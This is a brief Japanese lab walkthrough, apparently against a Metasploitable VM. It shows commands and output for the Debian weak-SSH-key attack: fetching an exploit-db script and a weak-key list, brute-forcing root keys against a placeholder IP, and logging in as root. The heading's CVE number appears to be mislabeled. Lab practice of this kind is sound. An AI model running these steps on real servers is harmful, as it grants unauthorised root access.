## CVE-2018-0166

対象ポート：22

[http://whitelily6u6.hateblo.jp/entry/2017/12/30/235718](http://whitelily6u6.hateblo.jp/entry/2017/12/30/235718)  
上記を参考に攻撃

## Kali Linux

```
root@kali:~# cd Downloads

// 攻撃ソースを取得
root@kali:~/Downloads# wget https://www.exploit-db.com/download/5720
root@kali:~/Downloads# mv 5720 5720.py

// 辞書攻撃のための鍵リストを取得
root@kali:~/Downloads# wget https://github.com/g0tmi1k/debian-ssh/raw/master/common_keys/debian_ssh_rsa_2048_x86.tar.bz2
root@kali:~/Downloads# tar jfx debian_ssh_rsa_2048_x86.tar.bz2

// 鍵リストを使用し総当り
root@kali:~/Downloads# python 5720.py rsa/2048/ [対象サーバIP] root

// 結果
Key Found in file: 57c3115d77c56390332dc5c49978627a-5429
Execute: ssh -lroot -p22 -i rsa/2048//57c3115d77c56390332dc5c49978627a-5429 [対象サーバIP]

Tested 21671 keys | Remaining 11097 keys | Aprox. Speed 11/sec

// 対象サーバにSSHログインを実行
root@kali:~/Downloads# ssh -lroot -p22 -i rsa/2048//57c3115d77c56390332dc5c49978627a-5429 [対象サーバIP]

Last login: Thu Oct 17 00:05:45 2019 from :0.0
Linux metasploitable 2.6.24-16-server #1 SMP Thu Apr 10 13:58:00 UTC 2008 i686

The programs included with the Ubuntu system are free software;
the exact distribution terms for each program are described in the
individual files in /usr/share/doc/*/copyright.

Ubuntu comes with ABSOLUTELY NO WARRANTY, to the extent permitted by
applicable law.

To access official Ubuntu documentation, please visit:
http://help.ubuntu.com/

// rootでのログイン成功

```